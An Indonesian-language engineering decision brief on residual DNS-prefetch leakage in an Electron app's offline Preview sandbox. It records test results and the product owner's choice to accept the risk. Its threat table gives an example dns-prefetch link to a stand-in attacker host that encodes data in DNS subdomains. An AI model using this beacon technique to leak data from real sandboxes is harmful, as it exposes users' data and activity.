# MF Motion Gen 2.0 — Sprint 10A PO Decision Brief: Candidate D Residual DNS Risk

**Tanggal:** 2026-12-03  
**Keputusan Arsitektur Acuan Saat Ini:** **Candidate D — Offline-first** *(Online Preview tetap deferred ke Phase 10D; Online Export tetap `ONLINE_EXPORT_DEFERRED_TO_10D`)*  
**Status Task:** **Keputusan PO Ditetapkan (2026-12-03) — `Option A: Accept Residual DNS Risk`** *(Decision Brief Difinalisasi; **Bukan Otorisasi Implementasi Baru**)*  
**Runtime Teruji:** Windows x64, Electron `45.4.1`, Chromium `156.0.8078.100`, Node.js `v24.22.3`, `@hyperframes/engine@0.9.93`, `@hyperframes/producer@0.9.93`  
**Sumber Bukti:** Gate 0 PoC (`poc/sprint10-gate0/`), Candidate D Network Isolation Verification (`task-9541`, `poc/sprint10-candidate-d-isolation/`), Permission/WebRTC Hardening Verification (`task-9519`/`9523`/`9528`), dan DNS Prefetch Mitigation Feasibility (`task-9600`–`task-9641`, `poc/sprint10-candidate-d-dns-mitigation/`, [DNS_PREFETCH_MITIGATION_FEASIBILITY.md](file:///f:/PROJECT/MF%20Motion%20Gen/docs/sprint10/DNS_PREFETCH_MITIGATION_FEASIBILITY.md))

---

## 1. Tujuan & Batasan

Dokumen ini disusun agar Product Owner (PO) dapat menentukan **tingkat jaminan isolasi DNS** yang wajib dipenuhi oleh **Candidate D** pada tahap Sprint 10A. Dokumen ini **tidak memilih keputusan atas nama PO** dan **tidak menyetujui atau menerapkan perubahan produksi apa pun** (`A3`, `C2`, `--no-proxy-server`, perubahan DNS/proxy global, maupun pembukaan kembali Candidate A/B/C tetap di luar scope).

---

## 2. Klasifikasi Bukti yang Digunakan

- **`TERBUKTI`:** Teramati langsung dari eksekusi runtime (`task-9541`, `task-9600`–`task-9641`, `task-9519`/`9523`/`9528`, `task-9268`, `task-9337`, `task-9386`, `task-9417`) atau verifikasi source code & biner `electron.exe`.
- **`DIDUKUNG DOKUMENTASI`:** Konsisten dengan spesifikasi Electron `45.4.1` (`electron.d.ts`), Chromium CSP/speculative hints, atau kode policy di repository tanpa klaim melebihi apa yang diuji.
- **`HIPOTESIS`:** Mekanisme atau dampak yang masuk akal secara teknis namun belum dibuktikan pada eksperimen terkontrol.
- **`BELUM DIKETAHUI`:** Belum ada data pengukuran runtime atau investigasi implementasi yang memadai.

---

## 3. Analisis Risiko Residual pada Candidate D Saat Ini

### 3.1 Apa yang Sudah Terbukti Diblokir oleh CSP, Network Policy, dan Hardening (`TERBUKTI`)

Pada verifikasi isolasi Candidate D (`task-9541`) serta regresi hardening (`task-9519`, `task-9523`, `task-9528`):
- **HTTP / HTTPS payload:** `fetch()`, `XMLHttpRequest`, `<img>`, `<script>`, `<link rel="stylesheet">`, dan `<iframe src>` ke `http://` maupun `https://` seluruhnya gagal di layer CSP (`ERR_BLOCKED_BY_CSP`) sebelum masuk stack Chromium URLRequest (`URL_REQUEST_START_JOB: 0`, `0` hit di sentinel HTTP/HTTPS).
- **WebSocket:** `ws://` dan `wss://` ditolak sebelum TCP/TLS handshake (`0` TCP connect, `0` TLS errors, `0` upgrade hit).
- **Redirect & Navigasi:** Redirect `302` HTTP→HTTPS, HTTPS→HTTP, dan HTTPS→loopback terhenti di Hop 1; `window.open()`, navigasi top-level `<a href>`, navigasi non-entry `mf-asset://`, serta `fetch()` dari dalam `<iframe srcdoc>` ditolak (`popup` / `navigation` telemetry tercatat; `0` hit sentinel).
- **Loopback & Local Network:** Akses `fetch()` dan `WebSocket` ke `127.0.0.1`, `localhost`, `[::1]`, serta LAN IPv4 (`192.168.1.100`) seluruhnya diblokir (`0` hit sentinel).
- **Preconnect hint:** `<link rel="preconnect">` tidak membuka koneksi TCP (`preTcp: 0`, `TCP_CONNECT: 0`, `SSL_CONNECT: 0`) karena Preview session tidak memanggil `session.preconnect(...)`.
- **Static HTML `<link rel="dns-prefetch">`:** Diblokir lebih awal pada tahap `validateCompositionPreflight` (`EXTERNAL_NETWORK_DISALLOWED`).
- **Permission & WebRTC non-proxied UDP (`task-9519`):** `geolocation`, `camera`, `microphone`, `notifications`, `usb`/`hid`/`serial` device permissions, `permissions.query`, dan `iframe srcdoc` permissions seluruhnya ditolak; `getWebRTCIPHandlingPolicy()` terkonfirmasi `"disable_non_proxied_udp"` (`0` paket UDP STUN ke listener lokal).
- **Gate 0 konteks historis:** Kelemahan rancangan awal transport online (`onBeforeSendHeaders` `0` panggilan pada `protocol.handle("https")`, font CORS parsial, dan loopback bypass bila tanpa `<-loopback>`) tidak berdampak ke jalur offline murni Candidate D karena skema `http://`/`https://` tidak dibuka bagi Preview.

### 3.2 Apa yang Masih Dapat Dilakukan Dynamic JavaScript (`TERBUKTI`)

- Pada komposisi yang lolos `validateCompositionPreflight` (tidak memuat tag statis eksternal di HTML), **JavaScript dinamis yang dieksekusi di dalam Preview** (`document.createElement("link")` dengan `rel="dns-prefetch"` atau penyisipan `<iframe srcdoc='<link rel="dns-prefetch" ...>'>`) **tetap diproses Chromium `156`**.
- Baik CSP `default-src 'none'` (`setupAssetProtocolHandler`) maupun `session.webRequest.onBeforeRequest` (`registerCentralizedNetworkPolicy`) maupun ke-6 kandidat mitigasi *scoped*/*feature* (`M1` SOCKS5 blackhole, `M1b` HTTP blackhole, `M2` `X-DNS-Prefetch-Control: off` + `prefetch-src 'none'`, `M3` `disableBlinkFeatures: "LinkPrefetch,Prerender2"`, `M4` `Preferences` JSON, `M6` `--disable-features`) **tidak menghentikan** `dns-prefetch` dinamis tersebut (`task-9641`).

### 3.3 Bukti Aktivitas DNS yang Tersedia (`TERBUKTI`)

- Pada `task-9541` (`ISO-DNS-01`) dan `task-9634`–`task-9641` (`baseline` serta `M1`–`M6`), penyisipan `<link rel="dns-prefetch">` menghasilkan pada Chromium NetLog:
  - `HOST_RESOLVER_MANAGER_REQUEST` (`is_speculative: true`)
  - `HOST_RESOLVER_SYSTEM_TASK`
  - `HOST_RESOLVER_DNS_TASK` (`A` dan `HTTPS`/SVCB)
  - `DNS_TRANSACTION_QUERY` dan `DNS_TRANSACTION_ATTEMPT`
  - Pada `task-9634` (`baseline`), tercatat langsung `UDP_BYTES_SENT` sebesar `80` byte menuju resolver DNS (`1.1.1.1:53`).
- Aktivitas Chromium WPAD (`wpad:80`) juga teramati pada proxy default (`task-9386`, `task-9541`).

### 3.4 Apa yang Belum Terbukti Terkait Paket DNS pada OS/NIC (`BELUM DIKETAHUI`)

- Pengukuran pada seluruh eksperimen ini menggunakan **Chromium NetLog internal**, bukan *packet capture* level OS/NIC (seperti Wireshark/Npcap atau ETW DNS tracing).
- **Konsekuensi pembuktian:**
  - Keluarnya query DNS dari built-in Chromium DNS client (`UDP_BYTES_SENT` ke `1.1.1.1:53` & `DNS_TRANSACTION_QUERY`) sudah **`TERBUKTI`** di NetLog.
  - Perilaku penuh di luar proses Chromium—misalnya apakah `HOST_RESOLVER_SYSTEM_TASK` pada Windows selalu meneruskan paket keluar NIC, dilayani cache resolver OS Windows, atau diblokir firewall eksternal—berstatus **`BELUM DIKETAHUI`** dari instrumen PoC yang ada.

### 3.5 Dampak Risiko Terhadap Konsep Offline Preview

- **Offline Preview tetap menghentikan pengiriman maupun penerimaan konten/aset lewat HTTP, HTTPS, WS, WSS, TCP, dan TLS (`TERBUKTI`).** Tidak ada skrip, gambar, font, media, maupun payload respons HTTP/WS eksternal yang dapat dimuat ke renderer atau dikirim melalui request HTTP/WS/WebSocket.
- **Namun, Offline Preview Candidate D tanpa kontrol resolver tambahan tidak memberikan jaminan *zero-DNS* (`TERBUKTI`).** Komposisi HTML/JS tidak tepercaya masih dapat memicu DNS lookup keluar untuk domain arbitrer melalui `<link rel="dns-prefetch">` dinamis.

### 3.6 Klasifikasi Dampak Keamanan: Kerahasiaan Konten, Integritas, vs Metadata Jaringan

| Dimensi | Penilaian Berbasis Bukti | Status Bukti |
|---|---|---|
| **Integritas Aplikasi & Render** | **Tidak terpengaruh.** JS tidak tepercaya tetap terisolasi (`sandbox: true`, `contextIsolation: true`, nol Node/IPC, permission & device denied, `mf-asset://` read-only path-contained); `dns-prefetch` hanya mengembalikan resolusi nama internal ke Net stack tanpa menjalankan kode remote. | **`TERBUKTI`** (batasan sandbox/CSP/permission teruji di `sprint2`, `task-9519`, `task-9541`) |
| **Kerahasiaan Konten & Eksfiltrasi Data Skala Bebas** | **Jalur payload utama tertutup (`HTTP/HTTPS/WS/WSS/WebRTC non-proxied UDP = 0`), TETAPI kanal samping (*side-channel*) DNS query berbasis subdomain ada secara teknis.** Melalui `<link rel="dns-prefetch" href="https://<data>.attacker.invalid">`, skrip JS dapat menyandikan string pendek (dalam batas panjang label DNS ≤ `63` karakter/label & total nama DNS, sesuai temuan RFC 1035 di `task-9634`) menjadi query DNS keluar **apabila** JS sudah memiliki akses ke data yang ada di DOM komposisi itu sendiri. *(Catatan batas fakta: Preview tidak memiliki akses ke filesystem host, `.mfproj` lain, maupun Studio preload IPC, sehingga data yang berada di DOM Preview hanyalah konten komposisi yang diimpor pengguna itu sendiri atau metadata runtime halaman DOM seperti ukuran layar/UA.)* | **`TERBUKTI`** adanya mekanisme lookup subdomain dinamis; besar dampak kebocoran terhadap aset/lingkungan user bergantung pada apa yang dibuka di Preview (**`DIDUKUNG DOKUMENTASI`** batas isolasi DOM & label DNS) |
| **Metadata Jaringan (Privacy / Signal Beacon)** | **Terpengaruh (`TERBUKTI`).** DNS resolver lokal/ISP/eksternal menerima query nama domain (termasuk timestamp eksekusi Preview serta domain atau *beacon string* yang dibentuk oleh komposisi JS tidak tepercaya). | **`TERBUKTI`** (`DNS_TRANSACTION_QUERY`, `UDP_BYTES_SENT` di NetLog) |

---

## 4. Opsi Keputusan untuk Product Owner

*(Ketiga opsi berikut disajikan objektif untuk dipilih oleh PO — tidak ada opsi yang diputuskan atas nama PO.)*

### Option A — Accept Residual DNS Risk

- **Deskripsi:** Mempertahankan Candidate D Offline-first dengan hardening yang sudah lulus (`CSP`, `webRequest` default-deny, path containment `mf-asset://`, permission/device lockdown, `disable_non_proxied_udp`), sambil mendokumentasikan secara jujur bahwa Candidate D **memblokir seluruh payload HTTP/HTTPS/WS/WSS/loopback/LAN, namun tidak menjamin zero-DNS** karena dynamic JS `<link rel="dns-prefetch">` di Electron `45.4.1` masih dapat memicu DNS resolver.
- **Konsekuensi Produk:**
  - Tidak ada perubahan ke `src/`, resolver global, proxy sistem, maupun stabilitas `RenderWorker`.
  - Release/security documentation harus menyatakan batas eksplisit ("zero HTTP/WS egress payload, bukan zero speculative DNS").
- **Trade-off Utama:** Menerima risiko metadata/side-channel DNS lookup spekulatif berbandwidth kecil dari komposisi JS tidak tepercaya; tetap membutuhkan kebijakan produk apakah komposisi eksternal tidak tepercaya dianggap berisiko metadata DNS.

### Option B — Require OS-Level DNS Containment

- **Deskripsi:** Menetapkan syarat produk bahwa Preview tidak boleh menghasilkan aktivitas DNS eksternal sama sekali (`zero-DNS guarantee`), sehingga investigasi harus bergeser ke penegakan batas jaringan di luar Chromium session API — yakni pada level sistem operasi atau network boundary (atau menginvestigasi ulang penegakan resolver global bila diotorisasi).
- **Fakta Teknis & Keterbatasan yang Wajib Dipertimbangkan (`TERBUKTI` / `DIDUKUNG DOKUMENTASI`):**
  - Electron `45.4.1` **tidak menyediakan mekanisme DNS containment per-session** (`task-9641`). Oleh karena itu, mekanisme di tingkat OS (mis. Windows Filtering Platform / firewall per-proses, network namespace / AppContainer tanpa kapabilitas jaringan `internetClient`) maupun switch resolver global seperti `A3` tidak bisa langsung diasumsikan berlaku hanya pada `WebContentsView` Preview tanpa memengaruhi proses Electron lain atau child process (`Browser` process memiliki `NetworkService` bersama untuk `StudioWindow` dan `PreviewContainerManager`!).
  - Dampaknya terhadap `StudioWindow`, Windows System Proxy, WPAD (`wpad:80`), auto-update/fitur online masa depan, serta `RenderWorker` (`chrome-headless-shell` di localhost) **harus diuji terpisah**:
    - Bila pembatasan diterapkan pada proses `NetworkService` Electron bersama, seluruh fitur jaringan `StudioWindow` dan system proxy/WPAD akan ikut terblokir.
    - Jika menggunakan pendekatan global seperti `A3` (`--host-resolver-rules`), masih ada risiko instabilitas historis `RenderWorker` (`0/3` di `task-9268`, `task-9233`) yang akar masalah internalnya belum tertangkap dump.
  - **Belum ada PoC, desain tervalidasi, maupun persetujuan implementasi untuk Option B.**

### Option C — Revisit Runtime Isolation Architecture

- **Deskripsi:** Mengevaluasi ulang arsitektur isolasi proses runtime untuk Preview apabila PO menginginkan **jaminan zero-DNS murni pada Preview tanpa memengaruhi `StudioWindow` atau stabilitas `RenderWorker` utama**.
- **Ruang Lingkup Konseptual (`HIPOTESIS` / `BELUM DIKETAHUI`):**
  - Karena `WebContentsView` Preview berbagi satu `NetworkService` browser-wide dengan `StudioWindow`, pemisahan total menuntut batas proses OS terpisah khusus Preview (misalnya helper/utility/subprocess renderer terpisah dengan AppContainer no-network capability, firewall OS per-executable/token, atau custom Chromium build yang menonaktifkan preresolver per-context)—**bukan** membuka kembali Candidate A/B/C untuk Online Preview.
  - Kompleksitas implementasi, perawatan build Windows, serta dampak UX Preview (mis. latensi IPC capture/compositing bila Preview dipindah ke proses terpisah dari `BrowserWindow.contentView`) sangat tinggi dan **belum diselidiki atau diuji**.

---

## 5. Matriks Perbandingan

| Kriteria | Option A (Accept Residual DNS Risk) | Option B (Require OS-Level DNS Containment) | Option C (Revisit Runtime Isolation Architecture) |
|---|---|---|---|
| **Zero-DNS guarantee** | **Tidak ada** (`TERBUKTI`: dynamic JS `dns-prefetch` memicu `DNS_TRANSACTION_QUERY` & `SYSTEM_TASK`) | Targetnya Ya, **belum tercapai tanpa trade-off global/OS** (`BELUM DIKETAHUI` efektivitas WFP/AppContainer di Electron `45.4.1`) | Targetnya Ya di level proses/OS terpisah (**`HIPOTESIS`** — belum ada desain/PoC) |
| **HTTP/HTTPS isolation** | **PASS (`TERBUKTI`)** — `0` hit di seluruh sentinel HTTP/HTTPS/WS/WSS/loopback/LAN (`task-9541`) | Bergantung implementasi baseline Candidate D + layer OS (**`DIDUKUNG DOKUMENTASI`** / `BELUM DIKETAHUI` interaksi) | Harus mempertahankan atau mengganti layer isolasi saat ini (`BELUM DIKETAHUI`) |
| **Scope enforcement** | Per-preview session (`preview-${sessionId}`) + `WebContents` (`TERBUKTI`) | **Cenderung process-wide / `NetworkService`-wide** karena `StudioWindow` & Preview berbagi `NetworkService` (`TERBUKTI` pada Electron `45.4.1`; isolasi OS per-WebContents `BELUM DIKETAHUI`) | Terpisah per-proses Preview khusus (`HIPOTESIS`) |
| **Studio impact** | **Nol dampak** (`TERBUKTI`: `defaultSession` & `StudioWindow` tidak tersentuh) | **Tinggi / Berisiko memutus System Proxy, WPAD, & akses jaringan sah Studio** jika diterapkan pada proses utama (`TERBUKTI` sifat shared `NetworkService`) | Rendah terhadap network policy Studio jika proses terpisah berhasil, **tinggi di arsitektur UI/compositing** (`BELUM DIKETAHUI`) |
| **Offline compatibility** | **PASS penuh (`TERBUKTI`)** — seluruh workflow Sprint 1–9 + Render Export lulus tanpa regresi (`task-9519`/`9523`/`9528`/`9541`) | **BELUM DIKETAHUI** untuk kontrol OS baru *(catatan: kontrol resolver `A3` terdahulu gagal intermiten `0/3` di `task-9268` dan `task-9233`)* | **BELUM DIKETAHUI** (memerlukan verifikasi ulang parity, seek, SVG/CSS/WebGL/font, dan frame capture) |
| **Implementation complexity** | **Sangat rendah** (hanya dokumentasi kebijakan & release note; hardening kode inti sudah selesai) | **Tinggi** (integrasi Windows AppContainer/WFP atau resolver lifecycle + mitigasi side effect proxy/worker) | **Sangat tinggi** (pemisahan arsitektur proses Preview / IPC / custom engine) |
| **Operational risk** | **Rendah di stabilitas app**; **risiko residu metadata/beacon DNS** bila user membuka HTML JS bermusuhan (`TERBUKTI`) | **Sedang–Tinggi** (risiko AV/UAC/izin admin Windows untuk WFP, proxy korporat rusak, atau instabilitas worker seperti `task-9268`) | **Tinggi** (kompleksitas IPC, memori, sinkronisasi timeline/UI dropdown overlay, debugging crash lintas proses) |
| **Evidence maturity** | **Tinggi (`TERBUKTI`)** — seluruh perilaku teruji di runtime aktual | **Rendah (`BELUM DIKETAHUI` untuk WFP/OS boundary; `TERBUKTI` kegagalan intermiten pada jalur `A3`)** | **Sangat rendah (`BELUM DIKETAHUI` / konseptual)** |

---

## 6. Rekomendasi Teknis *(Terpisah dari Keputusan Produk PO)*

*(Bagian ini merupakan penilaian teknis rekayasa berdasarkan bukti aktual, bukan persetujuan atau keputusan atas nama PO.)*

1. **Opsi yang paling selaras dengan kondisi arsitektur Candidate D dan kematangan bukti saat ini adalah `Option A` sebagai baseline Sprint 10A**, dengan syarat eksplisit bahwa dokumentasi produk tidak mengklaim *zero-DNS*.
   - **Alasan teknis (`TERBUKTI`):** Candidate D saat ini sudah mencapai 100% isolasi konten/payload (HTTP/HTTPS/WS/WSS/redirect/loopback/LAN = `0` hits), permission/device lockdown, WebRTC UDP lockdown, dan lulus seluruh regresi offline Sprint 1–9 (`99/99` unit test + seluruh E2E terkait). Sementara itu, seluruh 6 mekanisme per-session/WebContents di Electron `45.4.1` terbukti gagal memblokir dynamic `dns-prefetch`, dan opsi resolver process-wide (`A3`/`C2`) memiliki catatan kegagalan intermiten (`task-9268`/`task-9233`) atau kebocoran `wpad` (`task-9337`).
2. **Risiko yang harus disadari & diterima apabila PO memilih `Option A`:**
   - Skrip JS yang disematkan dalam komposisi lokal masih dapat memicu **DNS query spekulatif keluar** (`HOST_RESOLVER_SYSTEM_TASK` & `DNS_TRANSACTION_QUERY`, ≤ `63` karakter per label), sehingga berpotensi membocorkan sinyal eksekusi atau data yang sudah berada di dalam DOM komposisi melalui subdomain DNS.
   - Risiko dapat dikurangi sebagian di layer static analysis (memberi peringatan diagnostik non-blocking bila kode JS komposisi memanggil `"dns-prefetch"`), namun **tidak dapat ditutup 100%** oleh analisis statis JS terhadap obfuscated code.
3. **Bukti tambahan yang wajib ada apabila PO menolak `Option A` dan mengarah ke `Option B` atau `Option C`:**
   - **Packet capture OS/NIC nyata (ETW DNS / Wireshark)** pada baseline Candidate D vs kandidat OS-level untuk memastikan cakupan DNS di luar proses Chromium.
   - Untuk **Option B:** PoC terukur apakah kontrol OS (mis. AppContainer / WFP outbound rule) dapat mengisolasi proses yang ditarget tanpa memerlukan hak Administrator saat instalasi/runtime, tanpa memutus `chrome-headless-shell` ↔ localhost (`RenderWorker`), dan bagaimana dampaknya terhadap Windows System Proxy / `StudioWindow`. Jika jalur `A3` dipertimbangkan kembali, wajib tersedia *native crash/hang dump* yang menjelaskan kegagalan `task-9233` dan `task-9268`.
   - Untuk **Option C:** studi kelayakan desain subproses Preview terisolasi beserta estimasi dampak terhadap UI overlay (`WebContentsView`), parity visual, dan deadline Sprint 10.
4. **Kondisi pemicu peninjauan ulang keputusan (`Re-evaluation Triggers`):**
   - Perubahan ancaman model produk (mis. Preview direncanakan memuat dokumen dari sumber eksternal yang benar-benar tidak dikenal/adversarial secara massal, atau regulasi enterprise mewajibkan zero-DNS mutlak pada mesin offline).
   - Memasuki Phase 10D (*Online Export*) atau pembukaan kembali fitur *Passive Online Preview*.
   - Upgrade mayor Electron/Chromium yang memperkenalkan kontrol `dns-prefetch` per-`Session` yang belum ada pada `Electron 45.4.1`.

---

## 7. Keputusan Resmi PO (Tercatat — 2026-12-03)

Product Owner telah menetapkan keputusan resmi pada **2026-12-03**:

- **Pilihan Resmi PO:** **`Option A — Accept Residual DNS Risk`** di bawah arsitektur **Candidate D (Offline-first)**.
- **Opsi yang Tidak Dipilih:** `Option B` (*Require OS-Level DNS Containment*) dan `Option C` (*Revisit Runtime Isolation Architecture*) **tidak dipilih**.
- **Ketentuan & Batasan yang Berlaku:**
  1. **Zero-DNS guarantee bukan acceptance requirement Sprint 10A.** Residual *speculative DNS prefetch* dinamis oleh JavaScript pada Electron `45.4.1` diterima secara eksplisit dengan kewajiban dokumentasi batasan yang jujur (**Zero HTTP/WS payload egress — bukan zero-DNS guarantee**).
  2. Batasan isolasi wajib tetap ditegakkan sesuai baseline Candidate D yang teruji (`Zero HTTP/HTTPS/WS/WSS/loopback/LAN payload egress`, permission/device/WebRTC hardening pada `PreviewContainerManager`, containment `mf-asset://`, serta pemeliharaan penuh workflow offline Sprint 1–9).
  3. Keputusan ini **tidak** memberikan otorisasi untuk implementasi fitur baru, OS-level DNS containment, PoC DNS tambahan, pembukaan kembali Candidate A/B/C, maupun pengaktifan `A3`, `C2`, atau `--no-proxy-server`.
  4. Dokumentasi formal keputusan PO dicatat dalam [SPRINT10_PHASE10A_PO_ARCHITECTURE_DECISION.md](file:///f:/PROJECT/MF%20Motion%20Gen/docs/sprint10/SPRINT10_PHASE10A_PO_ARCHITECTURE_DECISION.md) §12.B.
